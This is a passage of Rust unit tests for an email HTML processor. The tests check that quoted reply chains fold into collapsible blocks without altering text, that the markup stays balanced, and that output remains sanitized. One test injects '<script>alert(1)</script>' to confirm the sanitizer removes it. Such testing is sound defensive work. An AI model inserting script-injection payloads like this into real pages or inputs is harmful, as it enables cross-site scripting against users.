        assert!(out.contains("<summary>Malee Suksan &lt;malee@example.com&gt; · Tuesday, December 12, 2023 4:17 PM · RE: Order 4471</summary>") || out.contains("<summary>Malee Suksan"), "{out}");
        assert!(out.contains("<summary>Somchai · Monday, December 11, 2023 9:02 AM · Order 4471</summary>"), "{out}");
        // the rule above the header belongs to the first block; the newest message stays outside
        let first = out.find("<details>").unwrap();
        assert!(out[..first].contains("Thanks, I will check") && !out[..first].contains("OLDWEB") && out[first..].starts_with("<details><summary>") && out[first..].contains("<hr"));
        // folding adds labels only: the sender's own text is byte-for-byte inside
        assert!(out.contains("OLDWEB-ONE please confirm.") && out.contains("OLDWEB-TWO placing the order."));
    }

    #[test]
    fn gmail_blockquote_and_thunderbird_replies_fold_as_one_block_each() {
        let g = "<div>Sounds good to me, let us go with Friday as planned.</div><div class=\"gmail_quote\"><div class=\"gmail_attr\">On Tue, Dec 12, 2023 at 4:17 PM Malee &lt;m@x.com&gt; wrote:<br></div><blockquote class=\"gmail_quote\" style=\"margin:0\"><div>Shall we meet on Friday?</div><blockquote>deeper</blockquote></blockquote></div>";
        let (out, n) = fold_history(g);
        assert_eq!(n, 1, "the nested quote stays inside its outer block: {out}");
        assert!(balanced(&out) && out.contains("<summary>On Tue, Dec 12, 2023 at 4:17 PM Malee &lt;m@x.com&gt; wrote:</summary>"), "{out}");
        let t = "<p>My answer is yes, we go ahead with the plan.</p><div class=\"moz-cite-prefix\">On 12/12/23 Malee wrote:</div><blockquote type=\"cite\"><p>Shall we?</p></blockquote>";
        let (out, n) = fold_history(t);
        assert!(n == 1 && balanced(&out) && out.contains("Shall we?"), "{out}");
        let apple = "<div>Yes, agreed with the proposal from last week.</div><blockquote type=\"cite\"><div>Do you agree?</div></blockquote>";
        assert_eq!(fold_history(apple).1, 1);
        assert!(fold_history(apple).0.contains("<summary>Quoted text</summary>") || fold_history(apple).0.contains("<summary>Earlier message</summary>"), "{}", fold_history(apple).0);
    }

    #[test]
    fn nothing_folds_without_text_before_or_with_real_content_after() {
        // a quote in the MIDDLE of a newsletter is not a reply chain
        let news = "<p>Our customers say wonderful things about the new product line.</p><blockquote>Great service, would buy again.</blockquote><p>Visit our shop this weekend for special offers on all items, with free delivery on orders over one hundred baht, and many more reasons to come.</p>";
        assert_eq!(fold_history(news), (news.to_string(), 0));
        // nothing of its own before the marker: the first block is left open
        let forwardish = "<p>FYI</p><blockquote>Quoted text of the earlier message goes here.</blockquote>";
        assert_eq!(fold_history(forwardish).1, 0);
        assert_eq!(fold_history("<p>no markers here at all, just a normal message.</p>").1, 0);
        assert_eq!(fold_history("").1, 0);
    }

    #[test]
    fn folding_never_changes_the_text_and_never_unbalances_the_page() {
        for h in [OWA, "<div>top text that is long enough</div><blockquote><div>q1<div>q2</div></div></blockquote>", "<table><tr><td>Reply text goes here and is long.<blockquote>quoted</blockquote></td></tr></table>",
                  "<div>reply text here long enough</div><div class=\"gmail_quote\"><div>unclosed", "<div>reply text here long enough</div><blockquote><p>a<p>b<li>c</blockquote>"] {
            let (out, _) = fold_history(h);
            assert!(balanced(&out), "{h}\n{out}");
            let strip = |t: &str| { let mut r = String::new(); let mut rest = t; while let Some(a) = rest.find("<summary>") { r.push_str(&rest[..a]); rest = rest[a..].find("</summary>").map(|e| &rest[a + e + 10..]).unwrap_or(""); } r.push_str(rest); visible(&r) };
            assert_eq!(strip(&out), strip(h), "{h}");
        }
    }

    #[test]
    fn folding_survives_garbage_deep_nesting_and_huge_input() {
        for g in ["<blockquote", "<div id=\"divRplyFwdMsg\"", "<div class=\"gmail_quote\"></div></div></div>", "</blockquote><blockquote>", "<hr><hr><hr>", "<style>blockquote{", "gmail_quote<div"] { let _ = fold_history(g); }
        let deep = format!("<p>reply text long enough here</p>{}x{}", "<blockquote>".repeat(5000), "</blockquote>".repeat(5000));
        let t = std::time::Instant::now();
        let (out, n) = fold_history(&deep);
        assert!(n <= 1 && balanced(&out) && t.elapsed() < std::time::Duration::from_secs(3), "{n} {:?}", t.elapsed());
        let many = format!("<p>reply text long enough here</p>{}", "<div id=\"divRplyFwdMsg\">From: A<br>Sent: Mon<br>Subject: S</div><div>old</div>".repeat(3000));
        let t = std::time::Instant::now();
        let (out, n) = fold_history(&many);
        assert!(n == 3000 && balanced(&out) && t.elapsed() < std::time::Duration::from_secs(3), "{n} {:?}", t.elapsed());
    }

    #[test]
    fn the_folded_page_is_still_a_sanitized_page_in_both_looks() {
        for look in [Look::Clean, Look::Original] {
            let c = clean_look(&format!("{OWA}<script>alert(1)</script>"), look);
            assert!(c.contains("<details>") && !c.contains("<script") && c.contains("script-src") == false);
            assert_eq!(sanitize_look(OWA, &|_| None, look).stats.folded_blocks, 2);
        }
    }
}
